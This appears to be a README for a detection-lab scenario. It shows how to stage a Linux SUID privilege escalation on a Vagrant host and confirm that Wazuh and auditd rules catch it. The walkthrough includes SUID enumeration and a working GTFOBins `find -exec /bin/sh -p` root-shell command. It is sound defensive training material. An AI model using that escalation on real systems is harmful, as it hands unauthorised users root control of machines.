# Scenario 10: Linux SUID Binary Privilege Escalation

**MITRE ATT&CK technique:** T1548.001 - Abuse Elevation Control Mechanism: Setuid and Setgid
**Target:** Ubuntu 22.04 with SUID bit set on `/usr/bin/find` and `auditd` `execve` logging
**Difficulty:** intermediate

## Setup

```bash
cd scenarios/10-suid-privesc
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire `/var/log/audit/audit.log` into `/var/ossec/etc/ossec.conf` on `privesc-host`:

```bash
vagrant ssh privesc-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>audit</log_format>\n    <location>/var/log/audit/audit.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

Install [wazuh-rules/suid-privesc.xml](../../wazuh-rules/suid-privesc.xml) on `wazuh-manager` (`/var/ossec/etc/rules/suid-privesc.xml`) and restart `wazuh-manager`.

## Attack walkthrough (from Kali)

1. **SSH into the target as unprivileged user `student`** (password: `student`):
   ```bash
   ssh student@192.168.56.29
   ```

2. **Enumerate SUID binaries** (`-perm -4000`):
   ```bash
   find / -perm -4000 -type f 2>/dev/null
   ```
   **Expected output:** `/usr/bin/find` appears in the list.

3. **Escalate to root via GTFOBins `find -exec`:**
   ```bash
   /usr/bin/find . -exec /bin/sh -p \; -quit
   id
   ```
   **Expected output:** `uid=1001(student) gid=1001(student) euid=0(root) groups=1001(student)`

## What Wazuh should show

- `auditd` logs `root_exec` (`euid=0`) events to `/var/log/audit/audit.log`.
- Built-in Wazuh `auditd` rules (**80790** / **80791**) and custom rule **100600** (level `13`, MITRE `T1548.001`) in [wazuh-rules/suid-privesc.xml](../../wazuh-rules/suid-privesc.xml) fire when `/usr/bin/find` spawns a root shell.

## Cleanup

```bash
vagrant destroy -f
```
